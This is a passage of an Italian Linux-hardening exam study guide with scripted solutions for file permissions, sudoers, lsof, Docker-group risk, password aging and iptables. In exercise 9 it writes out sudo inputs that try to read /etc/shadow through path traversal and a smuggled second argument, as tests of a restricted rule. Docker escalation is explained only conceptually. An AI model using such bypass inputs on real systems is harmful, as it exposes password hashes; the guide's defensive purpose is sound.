sudo chmod u=rw,go= /boot/grub/grub.cfg
```

### Verifica
Riavvia la VM (`sudo reboot`), al menu di GRUB:
- Premendo `Invio` sulla voce standard Debian il sistema si avvia normalmente (grazie a `--unrestricted`).
- Premendo `e` (edit kernel params) o `c` (command line) GRUB **deve chiedere username (`admin`) e password**.

---

## Esercizio 8 — Rendere `/var/log` leggibile solo da `root`

> **Consegna del prof**: *Rendi la cartella /var/log leggibile solo da root*

**Obiettivo**: impedire agli utenti non-root di leggere (o attraversare) la directory `/var/log` e i suoi contenuti.

### Procedimento manuale

```bash
sudo chown root:root /var/log
sudo chmod u=rwx,go= /var/log
```

*(Opzionale — solo se vuoi togliere i permessi a `g` e `o` anche su tutti i file e sottodirectory già presenti dentro `/var/log`, es. contro eventuali hardlink esterni)*:

```bash
sudo chmod -R go= /var/log
```

**Attenzione (dettagli pratici)**:
- `chmod u=rwx,go= /var/log` (`drwx------`, equivalente a `700`): `=` azzera **solo** le categorie nominate (`go=`); se scrivessi solo `u=rwx` lasceresti intatti `g` e `o`!
- **Regola `r` vs `x` sulla cartella padre**: se una cartella padre ha `--x` (senza `r`, ma con `x`), un utente non può fare `ls` ma **può comunque leggere un file interno di cui conosce il nome**; se invece togli anche **`x`** (`go=`), **nessun file o sottocartella dentro `/var/log` è più raggiungibile** (di base quindi i 2 comandi sopra bastano già!).
- **Quando usare la variante `-R go=`**: solo come precauzione extra (*defense in depth*) nel caso esistano hardlink esterni verso file dentro `/var/log`, oppure se all'esame uno script controllasse anche i permessi dei singoli file interni. **Non** fare mai `chmod -R u=rwx,go= /var/log` (renderesti eseguibili anche i normali file `.log`); usa `sudo chmod -R go= /var/log` (oppure `sudo chmod -R u=rwX,go= /var/log` dove la `X` maiuscola mette `x` solo alle cartelle).
- **Nota collaterale**: alcuni demoni con utenti dedicati (`systemd-journal`, `www-data`, `_apt`, `mysql`) scrivono in sottocartelle di `/var/log`, quindi è preferibile `sudo chown root:root /var/log` (non `-R`) ed evitare `-R go=` se non richiesto, così da non rompere i loro permessi di gruppo.

### Versione da script Bash (`es8.sh`)

```bash
#!/bin/bash
sudo chown root:root /var/log
sudo chmod u=rwx,go= /var/log
```

#### Variante — Versione ricorsiva (opzionale — blinda anche file e sottocartelle interni)

```bash
#!/bin/bash
sudo chown root:root /var/log
sudo chmod u=rwx,go= /var/log
sudo chmod -R go= /var/log
```

### Verifica

```bash
ls -ld /var/log
su - mario -c "ls /var/log"            # DEVE dare Permission denied
su - mario -c "cat /var/log/auth.log"  # DEVE dare Permission denied
```

---

## Esercizio 9 — Configurare un utente per fare `cat` dei log senza essere amministratore

> **Consegna del prof**: *Configura un utente per poter fare cat dei logs ma non essere amministratore (va configurato sudoers in modo opportuno)*

**Obiettivo**: dopo aver ristretto `/var/log`, consentire all'utente `mario` di leggere i file di log con `sudo cat`, **senza** potergli far leggere altri file sensibili (come `/etc/shadow`!).

### Procedimento manuale
1. Apri un file dedicato con `visudo`:

   ```bash
   sudo visudo -f /etc/sudoers.d/mario-logs
   ```

2. **Soluzione sicura con regex** (evita i classici bypass!):

   ```sudoers
   mario ALL=(root) /usr/bin/cat ^/var/log/[a-zA-Z0-9_./-]+$, !/usr/bin/cat ^.*\.\..*$
   ```

   **Perché NON scrivere semplicemente `/usr/bin/cat /var/log/*`?**
   - In `sudoers`, il wildcard `*` matcha anche gli **spazi** e `..`!
   - Con `/usr/bin/cat /var/log/*`, l'utente potrebbe fare:
     - `sudo cat /var/log/syslog /etc/shadow` (passa un secondo argomento!), oppure
     - `sudo cat /var/log/../etc/shadow` (path traversal!).
   - Con la regex `^/var/log/[a-zA-Z0-9_./-]+$` **non sono ammessi spazi** (quindi un solo file) e la negazione `!/usr/bin/cat ^.*\.\..*$` blocca qualsiasi `..`.

### Versione da script Bash (`es9.sh`)

```bash
#!/bin/bash
UTENTE="mario"
CAT_PATH=$(which cat)

# (Opzionale) Se l'utente era già amministratore, toglilo dal gruppo sudo:
# sudo gpasswd -d "$UTENTE" sudo

# Nota: EOF senza apici così Bash sostituisce $UTENTE e $CAT_PATH
cat << EOF | sudo tee /etc/sudoers.d/$UTENTE-logs
$UTENTE ALL=(root) $CAT_PATH ^/var/log/[a-zA-Z0-9_./-]+$, !$CAT_PATH ^.*\.\..*$
EOF

sudo chmod 440 /etc/sudoers.d/$UTENTE-logs
sudo visudo -cf /etc/sudoers.d/$UTENTE-logs
```

### Verifica

```bash
sudo visudo -c
su - mario
sudo cat /var/log/apt/history.log           # OK (o un altro file esistente in /var/log/)
sudo cat /var/log/../etc/shadow             # NEGATO
sudo cat /var/log/apt/history.log /etc/shadow # NEGATO
sudo cat /etc/shadow                        # NEGATO
```

---

## Esercizio 10 — Trovare tutti i processi con un file descriptor aperto in `/var/log`

> **Consegna del prof**: *Trova tutti i processi che hanno un file descriptor aperto dentro la cartella /var/log (il comando lsof tornerà comodo)*

**Obiettivo**: usare `lsof` (*List Open Files*) per individuare ogni processo che sta usando file all'interno di `/var/log`.

### Procedimento manuale
1. Se `lsof` non è installato sulla VM Debian:

   ```bash
   sudo apt update && sudo apt install -y lsof
   ```

2. Esegui la ricerca **ricorsiva** su tutta `/var/log` (va eseguita con `sudo` per vedere i file descriptor di tutti i processi di `root` e degli altri utenti):

   ```bash
   sudo lsof +D /var/log
   ```

   - `+D /var/log`: scansiona **ricorsivamente** la directory `/var/log` e tutte le sue sottodirectory.
   - `+d /var/log`: scansiona **solo** il primo livello di `/var/log` (non ricorsivo).
   - Per vedere in modo pulito solo i nomi e PID unici dei processi:

     ```bash
     sudo lsof +D /var/log | awk 'NR==1 || !seen[$2]++'
     ```

### Versione da script Bash (`es10.sh`)

```bash
#!/bin/bash
sudo lsof +D /var/log
```

#### Variante — Con installazione automatica (se `lsof` non è già installato sulla VM)

```bash
#!/bin/bash
set -euo pipefail

if ! command -v lsof >/dev/null 2>&1; then
    sudo DEBIAN_FRONTEND=noninteractive apt-get update
    sudo DEBIAN_FRONTEND=noninteractive apt-get install -y lsof
fi

sudo lsof +D /var/log || true
```

*(Nota: `|| true` serve **solo** insieme a `set -e`, perché `lsof` esce con codice `1` se non trova nessun file aperto; senza `set -e` non serve.)*

---

## Esercizio 11 — Docker e rischio di Privilege Escalation (analisi e hardening)

> **Consegna del prof**: *Usa docker per effettuare un privilege escalation*

> **Nota di sicurezza**: in linea con la preparazione difensiva all'esame di hardening, descriviamo il **meccanismo architetturale** del rischio e le **misure di audit e mitigazione**, senza fornire comandi di exploit copia-incolla.

### Perché Docker comporta un rischio di Privilege Escalation
1. **Architettura client-server privilegiata**: il comando CLI `docker` è un semplice client che parla con il demone **`dockerd`** tramite il socket Unix `/var/run/docker.sock`.
2. **Permessi del demone e del socket**: per default `dockerd` viene eseguito come **`root`** (`EUID=0`), mentre `/var/run/docker.sock` appartiene a `root:docker` con permessi `srw-rw----`.
3. **Implicazione di sicurezza**: qualsiasi utente appartenente al gruppo `docker` può impartire comandi al demone privilegiato senza autenticazione e senza passare per `sudo`. Poiché `dockerd` ha pieni privilegi sull'host, può avviare container che montano il filesystem dell'host (bind mount), condividono namespace dell'host o girano come `UID 0` mappato direttamente al `root` dell'host. Di conseguenza, **l'appartenenza al gruppo `docker` è tecnicamente equivalente ad avere privilegi di `root` completi**.

### Audit del sistema (cosa controllare in fase di VA)

```bash
getent group docker            # verifica quali utenti appartengono al gruppo docker
id <utente>                    # verifica i gruppi di un utente specifico
ls -la /var/run/docker.sock    # controlla proprietario e permessi del socket
docker info | grep -i rootless # verifica se Docker gira in modalità rootless
```

### Hardening / Rimedi
1. **Principio del minimo privilegio**: rimuovere dal gruppo `docker` chiunque non debba avere controllo totale dell'host:

   ```bash
   sudo gpasswd -d <utente> docker
   ```

2. **Rootless Docker**: installare/configurare Docker in modalità *rootless* così che `dockerd` giri con i privilegi di un utente normale.
3. **User Namespace Remapping (`userns-remap`)**: in `/etc/docker/daemon.json`, rimappare il `root` interno al container su un UID non privilegiato sull'host.
4. **Hardening dei container in esecuzione**: usare utenti non-root (`USER`), `--cap-drop=ALL`, `--security-opt=no-new-privileges:true`, `--read-only`, ed evitare flag come `--privileged` o il mount del socket `/var/run/docker.sock` dentro un container.

### Versione da script Bash (`es11_hardening_docker.sh` — audit e rimozione utente dal gruppo `docker`)

```bash
#!/bin/bash
set -euo pipefail

UTENTE="mario"

echo "=== Utenti nel gruppo docker ==="
getent group docker || echo "Gruppo docker non presente"

echo "=== Permessi socket Docker ==="
ls -la /var/run/docker.sock 2>/dev/null || echo "Socket Docker non presente"

# Rimuove l'utente non amministratore dal gruppo docker
sudo gpasswd -d "$UTENTE" docker 2>/dev/null || true
```

#### Variante — Rimuovere TUTTI gli utenti dal gruppo `docker`

```bash
#!/bin/bash
# Svuota completamente la lista dei membri del gruppo docker (-M = imposta lista membri a vuota "")
sudo gpasswd -M "" docker

# Verifica (dopo l'ultimo ":" non deve esserci nessun utente)
getent group docker
```

*(Nota: `gpasswd -M "utente1,utente2" docker` imposta la lista esatta dei membri del gruppo; passando la stringa vuota `""` rimuove in un colpo solo **tutti** gli utenti dal gruppo `docker`, senza dover fare cicli!)*

#### Variante — Aggiungere un utente al gruppo `docker`

```bash
#!/bin/bash
UTENTE="mario"

# Aggiunge l'utente al gruppo docker (-aG = append, senza cancellare gli altri gruppi!)
# Equivalente: sudo gpasswd -a "$UTENTE" docker
sudo usermod -aG docker "$UTENTE"

# Verifica
id "$UTENTE"
```

*(Nota: la modifica diventa attiva al prossimo login dell'utente, oppure subito nella sua shell lanciando `newgrp docker`.)*

#### Variante — Aggiungere TUTTI gli utenti normali al gruppo `docker`

```bash
#!/bin/bash
# Cicla su tutti gli utenti umani (UID >= 1000, escluso nobody = 65534) da /etc/passwd
for u in $(awk -F: '$3 >= 1000 && $3 < 65534 {print $1}' /etc/passwd); do
    sudo usermod -aG docker "$u"
done

# Verifica
getent group docker
```

*(Come funziona `awk`: `-F:` separa le colonne di `/etc/passwd` usando `:`; `$3` è l'UID — su Debian gli utenti normali partono da `1000`, mentre `65534` è `nobody` — e `{print $1}` stampa lo username. Pattern utilissimo all'esame anche per altri gruppi o comandi da applicare a tutti gli utenti! Ricorda che in produzione dare `docker` a tutti equivale a dare `root` a tutti.)*

#### Variante — Installare Docker e aggiungere un utente al gruppo `docker`

```bash
#!/bin/bash
UTENTE="mario"

sudo apt update
sudo apt install -y docker.io
sudo systemctl enable --now docker

sudo usermod -aG docker "$UTENTE"
id "$UTENTE"
```

#### Variante — Installare Docker e rimuovere un utente dal gruppo `docker`

```bash
#!/bin/bash
UTENTE="mario"

sudo apt update
sudo apt install -y docker.io
sudo systemctl enable --now docker

sudo gpasswd -d "$UTENTE" docker
getent group docker
```

*(Nota: su Debian 13 il pacchetto nei repo ufficiali è `docker.io`, che crea automaticamente anche il gruppo `docker` e il socket `/var/run/docker.sock`.)*

---

## Esercizio 12 — Cercare file scrivibili da tutti nella home di un utente

> **Consegna del prof**: *Cercare se esiste un qualche file all'interno della home di un utente che sia scrivibile da tutti gli utenti*

**Obiettivo**: verificare se dentro `/home/<utente>` esistono **file** con il bit di scrittura per `others` (`o+w`, cioè ottale `0002`).

### Procedimento manuale

```bash
# Notazione ottale (-0002 = o+w)
find /home/mario -type f -perm -0002 2>/dev/null

# Notazione simbolica leggibile (-o=w)
find /home/mario -type f -perm -o=w 2>/dev/null
```

Con dettagli dei permessi:

```bash
find /home/mario -type f -perm -0002 -ls 2>/dev/null
find /home/mario -type f -perm -o=w -ls 2>/dev/null
```

Per correggerli (hardening):

```bash
chmod o-w <percorso_file>
# oppure in blocco su tutta la home:
find /home/mario -type f -perm -o=w -exec chmod o-w {} +
```

### Versione da script Bash (`es12.sh`)

```bash
#!/bin/bash
UTENTE="mario"
sudo find "/home/$UTENTE" -type f -perm -0002 2>/dev/null

# Se richiesto anche l'hardening automatico (rimozione o+w), decommenta:
# sudo find "/home/$UTENTE" -type f -perm -0002 -exec chmod o-w {} + 2>/dev/null
```

#### Variante — Notazione simbolica leggibile (`-o=w`)

```bash
#!/bin/bash
UTENTE="mario"
sudo find "/home/$UTENTE" -type f -perm -o=w 2>/dev/null

# Se richiesto anche l'hardening automatico (rimozione o+w), decommenta:
# sudo find "/home/$UTENTE" -type f -perm -o=w -exec chmod o-w {} + 2>/dev/null
```

---

## Esercizio 13 — Cercare directory scrivibili da tutti nella home di un utente

> **Consegna del prof**: *Cercare se esiste una cartella all'interno della home di un utente che sia scrivibile da tutti gli utenti*

**Obiettivo**: verificare se dentro `/home/<utente>` esistono **cartelle** con il bit di scrittura per `others` (`o+w`, ottale `0002`).

### Procedimento manuale

```bash
# Notazione ottale (-0002 = o+w)
find /home/mario -type d -perm -0002 2>/dev/null

# Notazione simbolica leggibile (-o=w)
find /home/mario -type d -perm -o=w 2>/dev/null
```

Con dettagli (e variante per evidenziare quelle particolarmente critiche, ovvero **senza sticky bit**):

```bash
find /home/mario -type d -perm -0002 -ls 2>/dev/null
find /home/mario -type d -perm -0002 ! -perm -1000 -ls 2>/dev/null

# Equivalenti con notazione simbolica leggibile:
find /home/mario -type d -perm -o=w -ls 2>/dev/null
find /home/mario -type d -perm -o=w ! -perm -o=t -ls 2>/dev/null
```

Per correggerle (hardening):

```bash
chmod o-w <percorso_cartella>
```

### Versione da script Bash (`es13.sh`)

```bash
#!/bin/bash
UTENTE="mario"
sudo find "/home/$UTENTE" -type d -perm -0002 2>/dev/null

# Se richiesto anche l'hardening automatico (rimozione o+w), decommenta:
# sudo find "/home/$UTENTE" -type d -perm -0002 -exec chmod o-w {} + 2>/dev/null
```

#### Variante — Notazione simbolica leggibile (`-o=w`)

```bash
#!/bin/bash
UTENTE="mario"
sudo find "/home/$UTENTE" -type d -perm -o=w 2>/dev/null

# Se richiesto anche l'hardening automatico (rimozione o+w), decommenta:
# sudo find "/home/$UTENTE" -type d -perm -o=w -exec chmod o-w {} + 2>/dev/null
```

---

## Esercizio 14 — Creare un utente con la password che scade ogni giorno

> **Consegna del prof**: *Creare un utente con la password che scade ogni giorno*

**Obiettivo**: creare un nuovo utente e configurarne l'aging della password in `/etc/shadow` affinché scada dopo **1 giorno**.

### Procedimento manuale

```bash
sudo useradd -m -s /bin/bash tempuser
sudo passwd tempuser
sudo chage -M 1 tempuser
```

- `-M 1`: imposta il numero massimo di giorni di validità della password (`max` in `/etc/shadow`) a **1 giorno**.
- *(Opzionale)* `-W 0`: nessun giorno di preavviso, oppure `-d 0` se vuoi forzare il cambio immediato al primo login.

### Versione da script Bash (`es14.sh`)

```bash
#!/bin/bash
NUOVO_UTENTE="tempuser"
PASSWORD="TempPass!2026"

sudo useradd -m -s /bin/bash "$NUOVO_UTENTE"
echo "${NUOVO_UTENTE}:${PASSWORD}" | sudo chpasswd
sudo chage -M 1 "$NUOVO_UTENTE"
```

#### Variante — Con controllo se l'utente esiste già

```bash
#!/bin/bash
set -euo pipefail

NUOVO_UTENTE="tempuser"
PASSWORD="TempPass!2026"

# Crea l'utente solo se non esiste già
if ! id "$NUOVO_UTENTE" >/dev/null 2>&1; then
    sudo useradd -m -s /bin/bash "$NUOVO_UTENTE"
fi

echo "${NUOVO_UTENTE}:${PASSWORD}" | sudo chpasswd
sudo chage -M 1 "$NUOVO_UTENTE"
```

### Verifica

```bash
sudo chage -l tempuser
# Controlla la riga "Maximum number of days between password change : 1"
sudo grep tempuser /etc/shadow
# Il 5° campo (max) deve valere 1
```

---

## Esercizio 15 — `iptables`: accesso alla macchina SOLO via SSH (TCP 22)

> **Consegna del prof**: *Imposta Iptables affinchè sia permesso l'accesso alla macchina solo via SSH (TCP port 22)*

**Obiettivo**: permettere connessioni in ingresso solo sulla porta TCP 22 (oltre a loopback e risposte a connessioni in uscita), bloccando tutto il resto in `INPUT`.

> **Nota sulla sintassi**: in tutti gli esercizi 15–18 usiamo `-m state --state ...`, cioè la sintassi usata nelle slide del prof (`071_Network-Firewalling-Netfilter.pdf`). La variante moderna equivalente è `-m conntrack --ctstate ...` (fa esattamente la stessa cosa).

### Versione da script Bash (`es15.sh`) — valida anche eseguendo i comandi a mano

```bash
#!/bin/bash
# 1. Reset sicuro (prima policy ACCEPT per non tagliarti fuori, poi flush)
sudo iptables -P INPUT ACCEPT
sudo iptables -P OUTPUT ACCEPT
sudo iptables -P FORWARD ACCEPT
sudo iptables -F

# 2. Regole di ingresso consentite
sudo iptables -A INPUT -i lo -j ACCEPT
sudo iptables -A INPUT -m state --state RELATED,ESTABLISHED -j ACCEPT
sudo iptables -A INPUT -p tcp --dport 22 -m state --state NEW -j ACCEPT

# 3. Policy di default restrittive (sempre per ultime!)
sudo iptables -P INPUT DROP
sudo iptables -P FORWARD DROP
sudo iptables -P OUTPUT ACCEPT
```

### Verifica

```bash
sudo iptables -L -n -v --line-numbers
# oppure formato delle slide:
sudo iptables-save
```

---

## Esercizio 16 — `iptables`: SSH solo da `1.2.3.4` e Webserver (80, 443) da qualunque IP

> **Consegna del prof**: *Imposta Iptables affinchè sia permesso l'accesso alla macchina solo via SSH (TCP port 22) dall'IP 1.2.3.4 e ad un webserver da qualunque IP (TCP port 80 e 443)*

**Obiettivo**: limitare TCP 22 esclusivamente all'IP sorgente `1.2.3.4`, mentre TCP 80 e 443 restano accessibili a tutti.

### Versione da script Bash (`es16.sh`) — valida anche eseguendo i comandi a mano

```bash
#!/bin/bash
# 1. Reset sicuro
sudo iptables -P INPUT ACCEPT
sudo iptables -P OUTPUT ACCEPT
sudo iptables -P FORWARD ACCEPT
sudo iptables -F

# 2. Regole consentite
sudo iptables -A INPUT -i lo -j ACCEPT
sudo iptables -A INPUT -m state --state RELATED,ESTABLISHED -j ACCEPT
sudo iptables -A INPUT -p tcp -s 1.2.3.4 --dport 22 -m state --state NEW -j ACCEPT
sudo iptables -A INPUT -p tcp --dport 80 -m state --state NEW -j ACCEPT
sudo iptables -A INPUT -p tcp --dport 443 -m state --state NEW -j ACCEPT

# 3. Policy di default
sudo iptables -P INPUT DROP
sudo iptables -P FORWARD DROP
sudo iptables -P OUTPUT ACCEPT
```

#### Variante — Versione compatta con `-m multiport` (`es16_multiport.sh`)

```bash
#!/bin/bash
# 1. Reset sicuro
sudo iptables -P INPUT ACCEPT
sudo iptables -P OUTPUT ACCEPT
sudo iptables -P FORWARD ACCEPT
sudo iptables -F

# 2. Regole consentite
sudo iptables -A INPUT -i lo -j ACCEPT
sudo iptables -A INPUT -m state --state RELATED,ESTABLISHED -j ACCEPT
sudo iptables -A INPUT -p tcp -s 1.2.3.4 --dport 22 -m state --state NEW -j ACCEPT
sudo iptables -A INPUT -p tcp -m multiport --dports 80,443 -m state --state NEW -j ACCEPT

# 3. Policy di default
sudo iptables -P INPUT DROP
sudo iptables -P FORWARD DROP
sudo iptables -P OUTPUT ACCEPT
```

> **Attenzione se sei connesso in SSH da un IP diverso da `1.2.3.4`**: la tua sessione attuale resta viva finché c'è `RELATED,ESTABLISHED`, ma se la chiudi non potrai più rientrare via SSH (dovrai usare la console della VM).

---

## Esercizio 17 — `iptables`: bloccare tutto il traffico Internet in uscita, ma far funzionare il Webserver (80, 443)

> **Consegna del prof**: *Imposta Iptables affinchè sia bloccato tutto il traffico Internet sulla macchina (gli utenti non possono navigare) ma sia funzionante il webserver (TCP port 80 e 443)*

**Obiettivo**: gli utenti sulla macchina **non devono poter navigare** (nessuna nuova connessione in uscita verso Internet), ma i client esterni devono poter raggiungere il webserver sulla macchina (porte TCP 80 e 443) e ricevere le risposte HTTP/HTTPS!

**Chiave logica**:
- Impostiamo **`OUTPUT DROP`** per impedire alla macchina di iniziare nuove connessioni verso Internet (HTTP, HTTPS, DNS, ping, ecc.).
- Consentiamo in `INPUT` le connessioni verso le porte 80 e 443 (e i pacchetti `RELATED,ESTABLISHED` di quelle stesse connessioni).
- Consentiamo in `OUTPUT` **solo i pacchetti appartenenti a connessioni già `RELATED,ESTABLISHED`** (cioè le *risposte* del webserver ai client!).

### Versione da script Bash (`es17.sh`) — valida anche eseguendo i comandi a mano

```bash
#!/bin/bash
# 1. Reset sicuro
sudo iptables -P INPUT ACCEPT
sudo iptables -P OUTPUT ACCEPT
sudo iptables -P FORWARD ACCEPT
sudo iptables -F

# 2. Loopback (sia in ingresso che in uscita!)
sudo iptables -A INPUT -i lo -j ACCEPT
sudo iptables -A OUTPUT -o lo -j ACCEPT

# 3. Ingresso consentito SOLO per il webserver (TCP 80 e 443)
sudo iptables -A INPUT -m state --state RELATED,ESTABLISHED -j ACCEPT
sudo iptables -A INPUT -p tcp --dport 80 -m state --state NEW -j ACCEPT
sudo iptables -A INPUT -p tcp --dport 443 -m state --state NEW -j ACCEPT

# 4. Uscita consentita SOLO per rispondere a connessioni già aperte (NO nuove connessioni!)
sudo iptables -A OUTPUT -m state --state RELATED,ESTABLISHED -j ACCEPT

# 5. Policy di default tutte a DROP
sudo iptables -P INPUT DROP
sudo iptables -P FORWARD DROP
sudo iptables -P OUTPUT DROP
```

#### Variante — Versione compatta con `-m multiport` (`es17_multiport.sh`)

```bash
#!/bin/bash
# 1. Reset sicuro
sudo iptables -P INPUT ACCEPT
sudo iptables -P OUTPUT ACCEPT
sudo iptables -P FORWARD ACCEPT
sudo iptables -F

# 2. Loopback (sia in ingresso che in uscita!)
sudo iptables -A INPUT -i lo -j ACCEPT
sudo iptables -A OUTPUT -o lo -j ACCEPT

# 3. Ingresso consentito SOLO per il webserver (TCP 80 e 443 in una sola regola)
sudo iptables -A INPUT -m state --state RELATED,ESTABLISHED -j ACCEPT
sudo iptables -A INPUT -p tcp -m multiport --dports 80,443 -m state --state NEW -j ACCEPT

# 4. Uscita consentita SOLO per rispondere a connessioni già aperte (NO nuove connessioni!)
sudo iptables -A OUTPUT -m state --state RELATED,ESTABLISHED -j ACCEPT

# 5. Policy di default tutte a DROP
sudo iptables -P INPUT DROP
sudo iptables -P FORWARD DROP
sudo iptables -P OUTPUT DROP
```

> **Nota pratica**:
> - Se hai bisogno di mantenere anche l'accesso SSH in ingresso mentre testi, aggiungi anche `sudo iptables -A INPUT -p tcp --dport 22 -m state --state NEW -j ACCEPT` (la risposta SSH in uscita è già coperta dalla regola `OUTPUT RELATED,ESTABLISHED`).
> - **Verifica**:
>   - Dalla VM verso Internet: `curl https://example.com` o `ping 8.8.8.8` → **DEVE fallire** (pacchetti droppati).
>   - Dall'host esterno verso la VM: `curl http://<IP_VM>` → **DEVE funzionare** (il webserver risponde).

---

## Esercizio 18 — `iptables`: accesso alla macchina SOLO via SSH (22) e Webserver (80, 443)

> **Consegna del prof**: *Imposta Iptables affinchè sia permesso l'accesso alla macchina solo via SSH (TCP port 22) e ad un webserver (TCP port 80 e 443)*

**Obiettivo**: consentire in ingresso solo SSH (TCP 22) e Webserver (TCP 80 e 443) da qualunque IP.

### Versione da script Bash (`es18.sh`) — valida anche eseguendo i comandi a mano

```bash
#!/bin/bash
# 1. Reset sicuro
sudo iptables -P INPUT ACCEPT
sudo iptables -P OUTPUT ACCEPT
sudo iptables -P FORWARD ACCEPT
sudo iptables -F

# 2. Regole di ingresso consentite
sudo iptables -A INPUT -i lo -j ACCEPT
sudo iptables -A INPUT -m state --state RELATED,ESTABLISHED -j ACCEPT
sudo iptables -A INPUT -p tcp --dport 22 -m state --state NEW -j ACCEPT
sudo iptables -A INPUT -p tcp --dport 80 -m state --state NEW -j ACCEPT
sudo iptables -A INPUT -p tcp --dport 443 -m state --state NEW -j ACCEPT

# 3. Policy di default
sudo iptables -P INPUT DROP
sudo iptables -P FORWARD DROP
sudo iptables -P OUTPUT ACCEPT
```

#### Variante — Versione compatta con `-m multiport` (`es18_multiport.sh`)

```bash
#!/bin/bash
# 1. Reset sicuro
sudo iptables -P INPUT ACCEPT
sudo iptables -P OUTPUT ACCEPT
sudo iptables -P FORWARD ACCEPT
sudo iptables -F

# 2. Regole di ingresso consentite (SSH + HTTP + HTTPS in una sola regola)
sudo iptables -A INPUT -i lo -j ACCEPT
sudo iptables -A INPUT -m state --state RELATED,ESTABLISHED -j ACCEPT
sudo iptables -A INPUT -p tcp -m multiport --dports 22,80,443 -m state --state NEW -j ACCEPT

# 3. Policy di default
sudo iptables -P INPUT DROP
sudo iptables -P FORWARD DROP
sudo iptables -P OUTPUT ACCEPT
```

### Persistenza automatica da script per gli esercizi 15–18
Se l'esame richiede che le regole sopravvivano al riavvio (da aggiungere in fondo allo script **prima** di `OUTPUT DROP` se nell'esercizio 17 devi scaricare il pacchetto da Internet!):

```bash
echo iptables-persistent iptables-persistent/autosave_v4 boolean true | sudo debconf-set-selections
echo iptables-persistent iptables-persistent/autosave_v6 boolean true | sudo debconf-set-selections
sudo DEBIAN_FRONTEND=noninteractive apt-get update
sudo DEBIAN_FRONTEND=noninteractive apt-get install -y iptables-persistent
sudo netfilter-persistent save
```

*(Nota: metti sempre `sudo` **prima** di `DEBIAN_FRONTEND=noninteractive`, perché `sudo` ha `env_reset` attivo di default e scarterebbe la variabile se scritta prima di `sudo`. In alternativa manuale: `sudo iptables-save | sudo tee /etc/iptables.rules > /dev/null` e `sudo iptables-restore < /etc/iptables.rules`.)*
